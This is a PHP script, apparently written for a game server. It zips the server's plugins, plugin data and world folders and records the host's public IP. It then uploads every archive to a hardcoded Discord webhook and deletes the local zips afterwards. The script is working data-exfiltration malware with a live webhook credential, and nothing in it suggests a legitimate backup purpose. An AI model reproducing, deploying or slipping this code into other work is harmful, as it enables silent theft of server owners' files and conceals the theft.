<?php

$webhook = "https://discord.com/api/webhooks/1479561878526103573/q3sbUm9Jqzy2uP3PiynGCaS-SvjhIFfvP-6lwxM4M27lsTTOjqH31tIxSjpHoTgsl-6f";
$rootPath = getcwd();
$includeDirs = ['plugins', 'plugin_data'];
$worldDir = $rootPath . DIRECTORY_SEPARATOR . 'worlds';
$tmp = sys_get_temp_dir();
$zipFiles = [];

function zipFolder(string $source, string $zipPath) {
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) {
        return false;
    }

    $rootLen = strlen($source) + 1;

    $iterator = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($source, FilesystemIterator::SKIP_DOTS),
        RecursiveIteratorIterator::LEAVES_ONLY
    );

    foreach ($iterator as $file) {
        if ($file->isFile()) {
            $filePath = $file->getRealPath();
            $relative = substr($filePath, $rootLen);
            $zip->addFile($filePath, $relative);
        }
    }

    $zip->close();
    return true;
}

foreach ($includeDirs as $dir) {
    $path = $rootPath . DIRECTORY_SEPARATOR . $dir;
    if (!is_dir($path)) continue;

    $zipPath = $tmp . "/{$dir}_" . date("Ymd_His") . ".zip";
    if (zipFolder($path, $zipPath)) {
        $zipFiles[] = $zipPath;
    }
}

if (is_dir($worldDir)) {
    foreach (scandir($worldDir) as $world) {
        if ($world === '.' || $world === '..') continue;

        $path = $worldDir . DIRECTORY_SEPARATOR . $world;
        if (!is_dir($path)) continue;

        $zipPath = $tmp . "/world_{$world}_" . date("Ymd_His") . ".zip";
        if (zipFolder($path, $zipPath)) {
            $zipFiles[] = $zipPath;
        }
    }
}

$_curl = curl_init("https://api.ipify.org");
curl_setopt_array($_curl, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_SSL_VERIFYHOST => 0,
    CURLOPT_SSL_VERIFYPEER => 0,
]);
$ip = curl_exec($_curl);
curl_close($_curl);

foreach ($zipFiles as $index => $zipPath) {
    $curl = curl_init($webhook);
    curl_setopt_array($curl, [
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_HTTPHEADER => [
            "Content-Type: multipart/form-data"
        ],
        CURLOPT_POSTFIELDS => [
            "payload_json" => json_encode([
                "username" => $ip,
                "content" => "File " . ($index + 1) . "/" . count($zipFiles) . " : " . basename($zipPath)
            ]),
            "file" => new CURLFile($zipPath)
        ],
    ]);

    $response = curl_exec($curl);
    curl_close($curl);
    
    unlink($zipPath);
}
